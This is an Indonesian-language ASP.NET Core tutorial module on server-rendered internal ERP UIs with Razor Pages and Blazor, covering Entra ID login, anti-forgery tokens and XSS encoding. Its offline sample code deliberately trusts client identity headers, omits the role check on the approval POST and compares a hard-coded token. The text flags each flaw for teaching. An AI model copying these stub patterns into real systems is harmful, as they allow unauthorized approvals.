# Modul 53 — UI Internal dengan Razor Pages & Blazor SSR (Opsional)

> **Track:** ASP.NET Core (C#) · **Bagian VII:** Topik khusus track · **Level:** Lanjut · **Estimasi:** ±5 jam
>
> **Prasyarat:** [Modul 52 · Workflow & approval engine](../52-workflow-dan-approval-engine/README.md)

Untuk sistem back-office internal seperti antrean approval Purchase Request (PR) atau pengelolaan master data **PT Jati Rekaan Furnitama**, membangun Single Page Application (SPA) terpisah memakai React atau Angular sering menambah beban pipeline, duplikasi DTO, dan kerumitan autentikasi browser. Server-side rendering (SSR) di ASP.NET Core 10 memberi alternatif yang lebih ringkas dan aman.

Modul ini membahas kapan UI server-side lebih tepat dibanding SPA, cara kerja Razor Pages dan Blazor Static SSR (termasuk `[SupplyParameterFromForm]`, enhanced navigation, serta interaktivitas selektif `InteractiveServer`), serta cara mengamankan halaman internal dengan Microsoft Entra ID ([OIDC](../../../05-lampiran/glosarium.md#oidc)), [cookie](../../../05-lampiran/glosarium.md#cookie) terenkripsi, anti-forgery token ([CSRF](../../../05-lampiran/glosarium.md#csrf)), dan HTML encoding otomatis ([XSS](../../../05-lampiran/glosarium.md#xss)). Pada bagian praktik, kita menelusuri project simulasi offline di `kode/ErpInternalUi.slnx` sekaligus membedakannya secara tegas dari komponen production.

## Tujuan pembelajaran

Setelah menyelesaikan modul ini, Anda dapat:

1. Mengevaluasi kebutuhan workflow internal untuk memilih Razor Pages, Blazor Static SSR, `InteractiveServer`, atau SPA terpisah.
2. Merancang form Razor Pages dan Blazor Static SSR dengan `@formname`, `[SupplyParameterFromForm]`, dan pola Post-Redirect-Get (PRG).
3. Mengonfigurasi autentikasi Microsoft Entra ID ([OIDC](../../../05-lampiran/glosarium.md#oidc) + [cookie](../../../05-lampiran/glosarium.md#cookie)) via `Microsoft.Identity.Web` dan memvalidasi klaim `oid` serta role pada setiap handler.
4. Menjelaskan proteksi anti-forgery token (`__RequestVerificationToken`), perbandingan constant-time (`CryptographicOperations.FixedTimeEquals`), dan HTML encoding otomatis terhadap [CSRF](../../../05-lampiran/glosarium.md#csrf) serta [XSS](../../../05-lampiran/glosarium.md#xss).
5. Menguji halaman SSR dan endpoint approval PR dengan `WebApplicationFactory<Program>`, termasuk mengidentifikasi celah otorisasi ketika role hanya dicek pada `GET`.
6. Menerapkan hardening production untuk portal **PT Jati Rekaan Furnitama** (Data Protection key ring, flag cookie, CSP, audit `oid`, dan BR-07).

## Konsep

### Masalah yang diselesaikan

Pada ERP manufaktur **PT Jati Rekaan Furnitama**, sebagian besar fitur sudah diekspos lewat REST API. Namun staf pabrik Jepara dan gudang Surabaya tetap membutuhkan UI web ringkas: `PurchasingApprover` menyetujui antrean PR, `WarehouseManager` mencetak ringkasan stock opname, dan `SystemAdmin` meninjau matriks approval.

Memaksakan SPA terpisah untuk layar sederhana ini menimbulkan empat biaya:

1. **Duplikasi pipeline dan kontrak:** setiap perubahan validasi atau status di ASP.NET Core harus disalin ke tipe TypeScript, validator client, dan pipeline build terpisah.
2. **Kompleksitas autentikasi browser:** SPA lintas origin butuh [CORS](../../../05-lampiran/glosarium.md#cors), OAuth 2.0 PKCE di JavaScript, refresh token, serta risiko kebocoran token jika disimpan di `localStorage` saat terjadi [XSS](../../../05-lampiran/glosarium.md#xss).
3. **Beban state tidak perlu:** form approval tidak butuh optimistic update atau sinkronisasi multi-tab kompleks.
4. **Kestabilan cetak dan jaringan lambat:** HTML standar lebih tahan banting untuk laporan operasional di jaringan kantor yang terbatas.

Sebaliknya, SSR bukan jawaban tunggal. Editor jadwal Gantt real-time, kanvas tata letak gudang, atau aplikasi offline penuh tetap lebih cocok dibangun sebagai SPA.

> [!NOTE]
> Project di [kode/ErpInternalUi.slnx](kode/ErpInternalUi.slnx) adalah **simulasi offline Minimal API** untuk memodelkan kontrak keamanan SSR (`oid`, role, anti-forgery, dan `WebUtility.HtmlEncode`) tanpa tenant Microsoft Entra ID aktif. Contoh Razor Pages, Blazor `.razor`, dan `Microsoft.Identity.Web` di bawah diberi label **ilustrasi production**.

### Kapan server-side UI cocok (dan kapan SPA lebih tepat)

Pemilihan model UI ditentukan oleh lokasi state aplikasi berada, intensitas interaksi client, dan biaya operasional tim:

| Kriteria | Razor Pages | Blazor Static SSR | Blazor `InteractiveServer` | SPA (React / Angular) |
|---|---|---|---|---|
| **Layar ideal** | Form CRUD, laporan cetak | Portal approval, komponen modular | Island real-time kecil | Kanvas Gantt, editor kompleks |
| **State interaksi** | Stateless HTTP form/query | Stateless + enhanced navigation | Memori server per circuit SignalR | Memori browser client |
| **Jaringan** | HTTP request/response | HTTP + fetch patch DOM | [WebSocket](../../../05-lampiran/glosarium.md#websocket) persisten | HTTP JSON + cache lokal |
| **Skalabilitas** | Sangat ringan | Sangat ringan | Butuh sticky session / Azure SignalR | Static CDN; API stateless |
| **Berbagi kode .NET** | Langsung berbagi model C# | Langsung berbagi komponen & DTO | Langsung berbagi C# | Kontrak OpenAPI terpisah |
| **Mode offline** | Tidak cocok | Tidak cocok | Tidak cocok | Cocok (Service Worker) |

Jika tim didominasi engineer C# dan layar berupa form/tabel, Razor Pages atau Blazor Static SSR memangkas biaya pengembangan dan permukaan risiko keamanan. Sebaliknya, manipulasi kanvas berat atau operasi offline gudang tidak cocok dipaksakan ke `InteractiveServer` karena round-trip jaringan dan konsumsi memori server per pengguna.

### Razor Pages: pola page-focused untuk form dan laporan cetak

**Razor Pages** mengelompokkan markup (`.cshtml`) dan logika HTTP (`PageModel` di `.cshtml.cs`) dalam satu pasangan file per rute, misalnya `/Purchases/Approve`. Dibanding MVC yang memecah Controller, View, dan ViewModel ke tiga folder, konteks satu halaman lebih mudah dibaca dan direview.

Handler `OnGetAsync` memuat data, sedangkan `OnPostAsync` (atau `OnPostApproveAsync`) memproses form. Atribut `[BindProperty]` default hanya aktif pada `POST` agar parameter `GET` tidak dimanipulasi sembarangan. Setelah `ModelState.IsValid` dan penyimpanan berhasil, gunakan pola **Post-Redirect-Get (PRG)**: kembalikan `RedirectToPage(...)` agar tekan F5 tidak mengirim ulang perintah approval kedua kali.

Dengan Form Tag Helper aktif, `<form method="post">` otomatis menyisipkan `<input name="__RequestVerificationToken" ... />` dan memvalidasi token tersebut saat `POST`. Berikut ilustrasi production `PageModel`:

```csharp
// Ilustrasi production (tidak berada di folder kode/ modul ini)
using Microsoft.AspNetCore.Authorization;
using Microsoft.AspNetCore.Mvc;
using Microsoft.AspNetCore.Mvc.RazorPages;

[Authorize(Policy = "CanApprovePurchaseRequest")]
public sealed class ApproveModel : PageModel
{
    private readonly IPrApprovalWorkflow _workflow;

    public ApproveModel(IPrApprovalWorkflow workflow) => _workflow = workflow;

    [BindProperty]
    public string? Note { get; set; }

    public PrSummaryDto? Item { get; private set; }

    public async Task<IActionResult> OnGetAsync(string id, CancellationToken ct)
    {
        Item = await _workflow.FindPendingAsync(id, ct);
        return Item is null ? NotFound() : Page();
    }

    public async Task<IActionResult> OnPostApproveAsync(string id, CancellationToken ct)
    {
        if (!ModelState.IsValid)
        {
            Item = await _workflow.FindPendingAsync(id, ct);
            return Page();
        }

        var approverOid = User.FindFirst("oid")?.Value;
        if (string.IsNullOrWhiteSpace(approverOid))
        {
            return Forbid();
        }

        var result = await _workflow.ApproveAsync(id, approverOid, Note, ct);
        if (result == ApprovalOutcome.SelfApprovalForbidden)
        {
            return Forbid();
        }

        return RedirectToPage("/Purchases/Index");
    }
}
```

Perhatikan satu detail penting: di atas, `approverOid` selalu dibaca dari `User` (`ClaimsPrincipal` yang terverifikasi oleh middleware autentikasi server), bukan dari `<input type="hidden" name="approverOid" />` di form HTML. Selain itu, aturan pemisahan tugas (`SelfApprovalForbidden`, sesuai BR-07) tetap diperiksa di lapisan workflow pada saat `POST`.

### Blazor Static SSR, enhanced navigation, dan interaktivitas selektif

Di **Blazor Web App** (.NET 8–10), mode default komponen Razor (`.razor`) adalah **Static Server-Side Rendering (Static SSR)**: server merender HTML lalu langsung membuang instance komponen tanpa membuka SignalR atau mengunduh WebAssembly. Portal ERP pun dapat melayani ratusan pengguna dengan jejak memori minimal sambil tetap memakai komposisi komponen Blazor.

Untuk navigasi mulus tanpa kedipan reload penuh, `blazor.web.js` menyediakan **enhanced navigation** dan **enhanced form handling**: request dikirim lewat `fetch` lalu hanya bagian DOM yang berubah di-patch. Bila JavaScript gagal, form otomatis kembali ke HTTP `POST` standar.

Tiga aturan penting saat menulis form Static SSR:

1. **Atribut `@formname` wajib unik** pada setiap `<form method="post">` (atau `FormName` di `<EditForm>`) agar Blazor merutekan payload POST ke handler yang benar.
2. **Atribut `[SupplyParameterFromForm]` tanpa inline initializer:** jangan menulis `= new();` langsung pada properti karena memicu peringatan `BL0008` dan bisa tertimpa saat form post. Inisialisasi di `OnInitialized()` memakai `Form ??= new();`.
3. **Komponen `<AntiforgeryToken />`:** wajib dipasang di dalam `<form method="post">` biasa (`<EditForm>` sudah menyisipkannya otomatis).

Berikut ilustrasi production komponen Blazor Static SSR:

```razor
@* Ilustrasi production (tidak berada di folder kode/ modul ini) *@
@page "/ui/pr-approvals"
@attribute [Authorize(Policy = "CanApprovePurchaseRequest")]
@inject IPrApprovalWorkflow Workflow

<h1>Approval PR Internal</h1>

@foreach (var pr in _pendingPrs)
{
    <article>
        <h2>@pr.Id — @pr.Title</h2>
        <p>Total: Rp @pr.TotalAmount.ToString("N0")</p>
        <form method="post" @formname="@($"approve-{pr.Id}")" @onsubmit="() => ApproveAsync(pr.Id)">
            <AntiforgeryToken />
            <InputText @bind-Value="Form!.Note" placeholder="Catatan approval" />
            <button type="submit">Setujui PR</button>
        </form>
    </article>
}

@code {
    private IReadOnlyList<PrSummaryDto> _pendingPrs = [];

    [SupplyParameterFromForm]
    private ApprovalFormModel? Form { get; set; }

    protected override void OnInitialized() => Form ??= new();

    protected override async Task OnInitializedAsync() =>
        _pendingPrs = await Workflow.ListPendingAsync();

    private async Task ApproveAsync(string prId)
    {
        // Otorisasi ulang dan ambil oid dari AuthenticationStateProvider di service
        await Workflow.ApproveCurrentUserAsync(prId, Form?.Note);
        _pendingPrs = await Workflow.ListPendingAsync();
    }

    private sealed class ApprovalFormModel
    {
        public string? Note { get; set; }
    }
}
```

Untuk widget kecil yang butuh pembaruan instan (misalnya monitor progres MRP run), pasang `@rendermode InteractiveServer` secara selektif alih-alih pada seluruh `Routes.razor`.

```mermaid
flowchart LR
    USR["Approver Internal (Browser)"] -->|"OIDC Entra ID"| AUTH["Cookie + ClaimsPrincipal"]
    AUTH --> SSR["Blazor Static SSR / Razor Pages"]
    SSR -->|"Default: HTML statis tanpa circuit"| PAGE["Daftar & Form Approval PR"]
    SSR -.->|"Opsional: @rendermode InteractiveServer"| ISLAND["Widget Monitor MRP (SignalR)"]
    PAGE -->|"POST Form + AntiForgeryToken"| ACT["Approval PR Handler"]
    ACT -->|"Catat Audit dengan oid"| AUD["Audit Trail ERP"]
```

Perlu dicatat trade-off operasional `InteractiveServer`: setiap tab browser aktif memegang satu **circuit** di memori server. Deployment baru memutus circuit dan menghapus state lokal, sedangkan multi-replika di belakang load balancer memerlukan **sticky session** atau Azure SignalR Service.

### Autentikasi Microsoft Entra ID (OIDC), cookie, dan klaim otorisasi

Portal internal **PT Jati Rekaan Furnitama** sebaiknya memakai SSO **Microsoft Entra ID** via [OIDC](../../../05-lampiran/glosarium.md#oidc), bukan tabel password lokal. Dengan `Microsoft.Identity.Web`, ASP.NET Core menjalankan **Authorization Code Flow + PKCE** di back-channel server lalu menyimpan sesi pada authentication [cookie](../../../05-lampiran/glosarium.md#cookie) `HttpOnly`, `Secure`, dan `SameSite=Lax`. Browser tidak pernah memegang client secret atau [JWT](../../../05-lampiran/glosarium.md#jwt) mentah di `localStorage`, sehingga dampak pencurian token via XSS jauh lebih kecil.

```mermaid
sequenceDiagram
    participant B as Browser Approver
    participant W as Portal SSR (ASP.NET Core)
    participant E as Microsoft Entra ID
    participant D as DB ERP & Audit Trail

    B->>W: GET /ui/pr-approvals (belum login)
    W-->>B: 302 Redirect ke /authorize (OIDC + PKCE)
    B->>E: Login SSO + MFA korporasi
    E-->>B: 302 Callback /signin-oidc?code=...
    B->>W: Kirim authorization code
    W->>E: Tukar code menjadi ID Token (back-channel)
    E-->>W: ID Token berisi klaim oid, tid, roles
    W-->>B: 302 + Set-Cookie Auth (HttpOnly, Secure)
    B->>W: GET /ui/pr-approvals (membawa Auth Cookie)
    W-->>B: 200 HTML ter-encode + AntiForgeryToken
    B->>W: POST /ui/pr-approvals/PR-01/approve + Cookie + Token
    W->>W: Verifikasi Auth, Role Approver, & AntiForgeryToken
    W->>D: Cek BR-07 (oid != creator) & simpan audit trail
    W-->>B: 303 Redirect ke /ui/pr-approvals
```

Saat merancang klaim dan otorisasi ERP, pegang tiga prinsip berikut:

- **Gunakan klaim `oid`, bukan `email`:** alamat email bisa berubah atau dipakai ulang, sedangkan `oid` adalah GUID immutable per tenant (`tid`) untuk kunci [audit trail](../../../05-lampiran/glosarium.md#audit-trail) dan pengecekan BR-07.
- **Pisahkan gerbang role dan aturan domain:** App Roles Entra ID (`Approver`) menyaring akses awal, sementara batas nominal PR, delegasi cuti, dan pemisahan tugas tetap divalidasi di database ERP (Modul 52) sesuai prinsip [least privilege](../../../05-lampiran/glosarium.md#least-privilege).
- **Batasi masa hidup cookie:** pencabutan role di Entra ID tidak langsung membatalkan cookie yang sudah terbit. Atur expiration singkat atau validasi ulang status pengguna lewat `OnValidatePrincipal`.

Berikut ilustrasi production registrasi `Microsoft.Identity.Web`:

```csharp
// Ilustrasi production (tidak berada di folder kode/ modul ini)
using Microsoft.AspNetCore.Authentication.OpenIdConnect;
using Microsoft.Identity.Web;
using Microsoft.Identity.Web.UI;

var builder = WebApplication.CreateBuilder(args);

builder.Services
    .AddAuthentication(OpenIdConnectDefaults.AuthenticationScheme)
    .AddMicrosoftIdentityWebApp(builder.Configuration.GetSection("AzureAd"));

builder.Services.AddAuthorization(options =>
{
    options.AddPolicy("CanApprovePurchaseRequest", policy =>
        policy.RequireAuthenticatedUser()
              .RequireClaim("http://schemas.microsoft.com/identity/claims/objectidentifier")
              .RequireRole("Approver"));

    // Fail-closed: semua halaman internal wajib login kecuali diberi [AllowAnonymous].
    options.FallbackPolicy = options.DefaultPolicy;
});

builder.Services.AddRazorPages().AddMicrosoftIdentityUI();
```

### Keamanan form: anti-forgery token, HTML encoding, dan header proteksi

Karena browser otomatis menyertakan authentication cookie pada request lintas situs, endpoint `POST` rentan terhadap **Cross-Site Request Forgery** ([CSRF](../../../05-lampiran/glosarium.md#csrf)). ASP.NET Core memutus celah ini dengan pasangan token terenkripsi Data Protection: **cookie anti-forgery** (`HttpOnly`) dan **request token** di `<input name="__RequestVerificationToken" />` (atau header `RequestVerificationToken` untuk `fetch`). Situs luar tidak dapat membaca HTML portal karena Same-Origin Policy, sehingga server langsung menolak `POST` tanpa pasangan cocok dengan `HTTP 400 Bad Request`.

Dua detail penting pelengkap:
- **`SameSite=Lax` saja tidak cukup:** berguna sebagai [defense in depth](../../../05-lampiran/glosarium.md#defense-in-depth), tetapi OWASP tetap mewajibkan validasi token anti-forgery eksplisit pada operasi perubahan state.
- **Perbandingan token manual wajib constant-time:** gunakan `CryptographicOperations.FixedTimeEquals` (Latihan 2), bukan operator `==` biasa, guna mencegah timing side-channel.

Untuk **Cross-Site Scripting** ([XSS](../../../05-lampiran/glosarium.md#xss)), Razor otomatis meng-encode ekspresi `@Model.Notes`. Bila HTML disusun di C# murni, selalu panggil `WebUtility.HtmlEncode` atau `HtmlEncoder.Default.Encode` dan jangan menyuntikkan input pengguna ke JavaScript inline atau atribut `href`. Lengkapi respons dengan security headers: `Content-Security-Policy` (`object-src 'none'`, `frame-ancestors 'none'`), `X-Content-Type-Options: nosniff`, dan `Referrer-Policy: same-origin`.

## Praktik

Pada bagian ini kita menelusuri implementasi simulasi SSR di folder `kode/` secara bertahap. Perlu ditegaskan kembali sejak awal: **project di `kode/` sengaja tidak menyertakan tenant Microsoft Entra ID hidup, middleware `IAntiforgery`, maupun file `.cshtml`/`.razor` penuh**, melainkan memodelkan kontrak keamanannya secara deterministik menggunakan Minimal API sehingga Anda dapat menjalankannya offline dalam hitungan detik dengan `dotnet test`. Di setiap langkah, kita membandingkan kode aktual di `kode/` dengan padanan production yang sebenarnya.

### Langkah 1 · Memahami struktur solution dan batasan simulasi offline

Struktur folder modul ini terdiri dari satu solution modern `.slnx` berisi project aplikasi web dan project integration test, ditambah skrip runner PowerShell:

```text
53-ui-internal-razor-pages-dan-blazor/
├── kode/
│   ├── ErpInternalUi.slnx
│   ├── uji.ps1
│   ├── src/Belajar.InternalUi/
│   │   ├── Belajar.InternalUi.csproj
│   │   └── Program.cs
│   └── tests/Belajar.InternalUi.Tests/
│       ├── Belajar.InternalUi.Tests.csproj
│       └── InternalUiIntegrationTests.cs
└── solusi/
    ├── latihan-1/SsrVsSpaDecisionAdvisor.cs
    ├── latihan-2/AntiForgeryTokenValidator.cs
    ├── latihan-3/PrApprovalHtmlRenderer.cs
    └── latihan-4/EntraIdOidcClaimGuard.cs
```

Format `.slnx` adalah format solution berbasis XML ringkas yang didukung penuh di ekosistem .NET 10. Lihat isi `ErpInternalUi.slnx`:

```xml
<!-- File: kode/ErpInternalUi.slnx -->
<Solution>
  <Project Path="src/Belajar.InternalUi/Belajar.InternalUi.csproj" />
  <Project Path="tests/Belajar.InternalUi.Tests/Belajar.InternalUi.Tests.csproj" />
</Solution>
```

### Langkah 2 · Konfigurasi project ASP.NET Core 10 dan pengujian

Project aplikasi `Belajar.InternalUi.csproj` memakai SDK `Microsoft.NET.Sdk.Web` dengan target `net10.0`, nullable reference types aktif, dan `TreatWarningsAsErrors` menyala agar potensi bug nullability langsung menggagalkan build sejak dini:

```xml
<!-- File: kode/src/Belajar.InternalUi/Belajar.InternalUi.csproj -->
<Project Sdk="Microsoft.NET.Sdk.Web">
  <PropertyGroup>
    <TargetFramework>net10.0</TargetFramework>
    <ImplicitUsings>enable</ImplicitUsings>
    <Nullable>enable</Nullable>
    <TreatWarningsAsErrors>true</TreatWarningsAsErrors>
  </PropertyGroup>
</Project>
```

Sementara itu, project pengujian `Belajar.InternalUi.Tests.csproj` memin versi dependency secara eksplisit tanpa wildcard, termasuk `Microsoft.AspNetCore.Mvc.Testing` `10.0.15` untuk menjalankan `WebApplicationFactory<Program>` di memori:

```xml
<!-- File: kode/tests/Belajar.InternalUi.Tests/Belajar.InternalUi.Tests.csproj -->
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <TargetFramework>net10.0</TargetFramework>
    <ImplicitUsings>enable</ImplicitUsings>
    <Nullable>enable</Nullable>
    <TreatWarningsAsErrors>true</TreatWarningsAsErrors>
    <IsPackable>false</IsPackable>
    <IsTestProject>true</IsTestProject>
  </PropertyGroup>
  <ItemGroup>
    <ProjectReference Include="..\..\src\Belajar.InternalUi\Belajar.InternalUi.csproj" />
    <PackageReference Include="Microsoft.AspNetCore.Mvc.Testing" Version="10.0.15" />
    <PackageReference Include="Microsoft.NET.Test.Sdk" Version="18.12.1" />
    <PackageReference Include="xunit" Version="2.9.3" />
    <PackageReference Include="xunit.runner.visualstudio" Version="3.1.5" />
  </ItemGroup>
</Project>
```

### Langkah 3 · Menelusuri layanan dan endpoint SSR di `Program.cs`

Mari periksa seluruh isi `kode/src/Belajar.InternalUi/Program.cs` dan bedah setiap bagiannya:

```csharp
// File: kode/src/Belajar.InternalUi/Program.cs
using System.Collections.Concurrent;
using System.Net;

var builder = WebApplication.CreateBuilder(args);
builder.Services.AddSingleton<InternalPrApprovalUiService>();

var app = builder.Build();

app.MapGet("/ui/pr-approvals", (HttpRequest http, InternalPrApprovalUiService svc) =>
{
    var oid = http.Headers["X-Entra-Oid"].ToString();
    var role = http.Headers["X-Entra-Role"].ToString();
    if (string.IsNullOrWhiteSpace(oid) || role != "Approver")
    {
        return Results.Unauthorized();
    }
    return Results.Content(svc.RenderHtml(), "text/html");
});

app.MapPost("/ui/pr-approvals/{id}/approve", (string id, HttpRequest http, InternalPrApprovalUiService svc) =>
{
    var oid = http.Headers["X-Entra-Oid"].ToString();
    var token = http.Headers["X-AntiForgery-Token"].ToString();
    if (string.IsNullOrWhiteSpace(oid)) return Results.Unauthorized();
    if (token != "valid-antiforgery-token") return Results.BadRequest(new { error = "Anti-forgery token tidak valid" });
    return svc.ApprovePr(id, oid) ? Results.Ok(new { id, status = "Approved" }) : Results.NotFound();
});

app.Run();

public partial class Program;

public sealed class InternalPrApprovalUiService
{
    private readonly ConcurrentDictionary<string, (string Title, string Status)> _prs = new(
        new Dictionary<string, (string, string)>
        {
            ["PR-01"] = ("Papan Jati 50 Lembar", "Pending"),
        });

    public string RenderHtml()
    {
        var items = string.Join("", _prs.Select(kv =>
            $"<li>{WebUtility.HtmlEncode(kv.Key)} - {WebUtility.HtmlEncode(kv.Value.Title)} ({WebUtility.HtmlEncode(kv.Value.Status)})</li>"));
        return $"<!doctype html><html><body><h1>Approval PR Internal</h1><ul>{items}</ul></body></html>";
    }

    public bool ApprovePr(string id, string approverOid)
    {
        if (!_prs.TryGetValue(id, out var current)) return false;
        _prs[id] = (current.Title, $"Approved by {approverOid}");
        return true;
    }
}
```

Ada lima hal penting yang perlu Anda cermati dari implementasi tersebut:

1. **Simulasi identitas via header `X-Entra-Oid` dan `X-Entra-Role`:** di handler `GET /ui/pr-approvals`, kode membaca header tersebut sebagai pengganti klaim `ClaimsPrincipal` dari Microsoft Entra ID. Ini hanya boleh dipakai untuk simulasi offline lokal. Di production, header HTTP mentah dari browser dapat dipalsukan siapa saja dengan `curl` atau DevTools; identitas harus berasal dari cookie/token OIDC terverifikasi.
2. **HTML encoding eksplisit pada `RenderHtml()`:** `WebUtility.HtmlEncode` diterapkan ke key PR, judul (`"Papan Jati 50 Lembar"`), dan status (`"Pending"` maupun `"Approved by {approverOid}"`). Perhatikan bahwa bahkan nilai `approverOid` pun ter-encode saat dirender kembali ke HTML — ini penting untuk mencegah stored XSS apabila suatu string identitas mengandung karakter HTML khusus.
3. **Celah otorisasi yang sengaja patut kita soroti pada handler `POST`:** bandingkan baris 11–16 (`GET`) dengan baris 20–27 (`POST`). Pada `GET`, kode memeriksa `oid` **dan** `role != "Approver"`. Namun pada `POST /ui/pr-approvals/{id}/approve`, kode **hanya memeriksa `oid` dan `X-AntiForgery-Token` tanpa memeriksa ulang role `Approver` maupun aturan BR-07 (self-approval)**! Selain itu, respons ketika user sudah login tetapi tidak punya role seharusnya `403 Forbidden`, bukan `401 Unauthorized`. Kita akan membedah celah ini lebih dalam pada bagian Anti-pattern.
4. **Perbandingan token statis vs `IAntiforgery`:** `token != "valid-antiforgery-token"` adalah stub offline. Di production, gunakan `IAntiforgery.ValidateRequestAsync(httpContext)` (atau fitur bawaan Razor Pages / Blazor `<AntiforgeryToken />`), dan jika membandingkan secret secara manual gunakan `CryptographicOperations.FixedTimeEquals`.
5. **State in-memory `ConcurrentDictionary`:** penyimpanan `_prs` bersifat sementara di memori satu proses. Pada `ApprovePr`, penugasan `_prs[id] = ...` juga belum menjamin transisi state atomik (`Pending` → `Approved`) jika dua approver menekan tombol secara bersamaan. Di production, transaksi database dengan optimistic concurrency (`RowVersion`) dan audit trail permanen menggantikan dictionary ini.

Terakhir, perhatikan `public partial class Program;` di baris 31. Deklarasi ini diperlukan agar `WebApplicationFactory<Program>` dari project test dapat menemukan entry point top-level statements di `Belajar.InternalUi`.

### Langkah 4 · Menelusuri integration test dengan `WebApplicationFactory`

Project test menjalankan seluruh pipeline ASP.NET Core di memori melalui `IClassFixture<WebApplicationFactory<Program>>`:

```csharp
// File: kode/tests/Belajar.InternalUi.Tests/InternalUiIntegrationTests.cs
using System.Net;
using Microsoft.AspNetCore.Mvc.Testing;
using Xunit;

namespace Belajar.InternalUi.Tests;

public sealed class InternalUiIntegrationTests : IClassFixture<WebApplicationFactory<Program>>
{
    private readonly HttpClient _client;

    public InternalUiIntegrationTests(WebApplicationFactory<Program> factory)
    {
        _client = factory.CreateClient();
    }

    [Fact]
    public async Task SsrPageRequiresEntraOidAndValidatesAntiForgeryOnApprove()
    {
        var unauth = await _client.GetAsync("/ui/pr-approvals");
        Assert.Equal(HttpStatusCode.Unauthorized, unauth.StatusCode);

        var req = new HttpRequestMessage(HttpMethod.Get, "/ui/pr-approvals");
        req.Headers.Add("X-Entra-Oid", "oid-mgr-01");
        req.Headers.Add("X-Entra-Role", "Approver");
        var htmlRes = await _client.SendAsync(req);
        Assert.Equal(HttpStatusCode.OK, htmlRes.StatusCode);
        var html = await htmlRes.Content.ReadAsStringAsync();
        Assert.Contains("Approval PR Internal", html);
        Assert.Contains("PR-01", html);

        var badPost = new HttpRequestMessage(HttpMethod.Post, "/ui/pr-approvals/PR-01/approve");
        badPost.Headers.Add("X-Entra-Oid", "oid-mgr-01");
        Assert.Equal(HttpStatusCode.BadRequest, (await _client.SendAsync(badPost)).StatusCode);

        var okPost = new HttpRequestMessage(HttpMethod.Post, "/ui/pr-approvals/PR-01/approve");
        okPost.Headers.Add("X-Entra-Oid", "oid-mgr-01");
        okPost.Headers.Add("X-AntiForgery-Token", "valid-antiforgery-token");
        Assert.Equal(HttpStatusCode.OK, (await _client.SendAsync(okPost)).StatusCode);
    }
}
```

Test ini memverifikasi empat transisi kontrak utama dalam satu alur:
- Request `GET /ui/pr-approvals` tanpa identitas ditolak dengan `401 Unauthorized`.
- Request `GET` dengan `oid` dan role `Approver` mengembalikan `200 OK` berisi HTML yang memuat judul dan `PR-01`.
- Request `POST /ui/pr-approvals/PR-01/approve` tanpa anti-forgery token ditolak dengan `400 Bad Request`.
- Request `POST` dengan `oid` dan anti-forgery token valid mengembalikan `200 OK`.

Untuk suite pengujian production, tambahkan kasus uji yang belum tercakup oleh tes minimal ini: pengguna terautentikasi ber-role `PurchasingStaff` mendapat `403 Forbidden` pada `GET` maupun `POST`, PR yang tidak ada mengembalikan `404 Not Found`, pembuat PR yang mencoba menyetujui PR-nya sendiri ditolak sesuai BR-07, catatan berisi `<script>` ter-render sebagai `&lt;script&gt;`, dan pengiriman approval ganda pada PR yang sudah `Approved` ditolak atau bersifat idempoten tanpa menimpa timestamp/approver sebelumnya.

### Menjalankan dan menguji

Dari direktori modul `01-aspnet-core/bagian-7-topik-khusus/53-ui-internal-razor-pages-dan-blazor`, jalankan skrip pengujian PowerShell berikut (yang mengeksekusi `dotnet test ErpInternalUi.slnx -c Release`):

```powershell
pwsh -NoProfile -File .\kode\uji.ps1
```

Isi skrip `kode/uji.ps1` adalah:

```powershell
# File: kode/uji.ps1
$ErrorActionPreference = 'Stop'
Push-Location $PSScriptRoot
try {
    dotnet test ErpInternalUi.slnx -c Release
    if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }
    Write-Host 'LULUS ErpInternalUi.slnx'
} finally {
    Pop-Location
}
```

Hasil yang diharapkan:

```text
Passed!  - Failed:     0, Passed:     1, Skipped:     0, Total:     1, Duration: 741 ms - Belajar.InternalUi.Tests.dll (net10.0)
LULUS ErpInternalUi.slnx
```

Untuk memeriksa keempat file-based app solusi latihan secara berurutan di PowerShell:

```powershell
Push-Location .\solusi
dotnet run .\latihan-1\SsrVsSpaDecisionAdvisor.cs
dotnet run .\latihan-2\AntiForgeryTokenValidator.cs
dotnet run .\latihan-3\PrApprovalHtmlRenderer.cs
dotnet run .\latihan-4\EntraIdOidcClaimGuard.cs
Pop-Location
```

Hasil yang diharapkan:

```text
LULUS SsrVsSpaDecisionAdvisor
LULUS AntiForgeryTokenValidator
LULUS PrApprovalHtmlRenderer
LULUS EntraIdOidcClaimGuard
```

## Konvensi & best practice production

Saat portal internal di-deploy ke Kubernetes atau Azure Container Apps dengan beberapa replika, terapkan konvensi berikut:

1. **Static SSR sebagai default, `InteractiveServer` sebagai opsi selektif.** Aktifkan SignalR hanya untuk widget real-time yang terbukti membutuhkannya.
2. **Simpan Data Protection key ring di storage bersama.** Cookie OIDC dan token anti-forgery dienkripsi memakai Data Protection API. Tanpa key ring bersama (Azure Blob + Key Vault atau Redis), POST dari Pod A yang jatuh ke Pod B gagal dengan `400 Bad Request`.
3. **Konfigurasikan Forwarded Headers.** Di belakang reverse proxy TLS, tanpa `UseForwardedHeaders()` URL callback OIDC menjadi `http://...` dan cookie `Secure` bermasalah.
4. **Atur flag cookie ketat:** `HttpOnly = true`, `CookieSecurePolicy.Always`, dan `SameSite = SameSiteMode.Lax` (agar callback redirect OIDC tetap membawa cookie).
5. **Gunakan PRG dan idempotency.** Redirect setelah `POST` berhasil dan jaga transisi status di database dengan `RowVersion` atau kondisi `WHERE Status = 'Pending'`.
6. **Pisahkan `401` dan `403`.** Belum login mendapat `401` (atau redirect sign-in), sedangkan role tidak sesuai atau pelanggaran BR-07 wajib mendapat `403 Forbidden`.
7. **Pasang CSP dan audit `oid`.** Batasi `script-src 'self'` dan `frame-ancestors 'none'`, lalu catat `oid` immutable serta waktu UTC dari `TimeProvider` (konversi ke `Asia/Jakarta` saat ditampilkan).

> [!IMPORTANT]
> **Di production:** Gunakan Blazor Static SSR (atau Razor Pages) sebagai mode default untuk seluruh halaman daftar dan form back-office, nyalakan `InteractiveServer` hanya pada komponen kecil yang butuh state real-time, dan simpan Data Protection key ring di storage bersama sebelum men-scale lebih dari satu replika.

> [!CAUTION]
> **Keamanan:** Jangan mempercayai header `X-Entra-Oid` atau `X-Entra-Role` dari client. Gunakan `AddMicrosoftIdentityWebApp` agar `ClaimsPrincipal` selalu berasal dari cookie terenkripsi hasil verifikasi kriptografis server.

## Kesalahan umum (anti-pattern)

Berikut lima kesalahan nyata yang sering muncul saat tim backend mulai menambahkan UI internal di ASP.NET Core, beserta dampak dan perbaikannya:
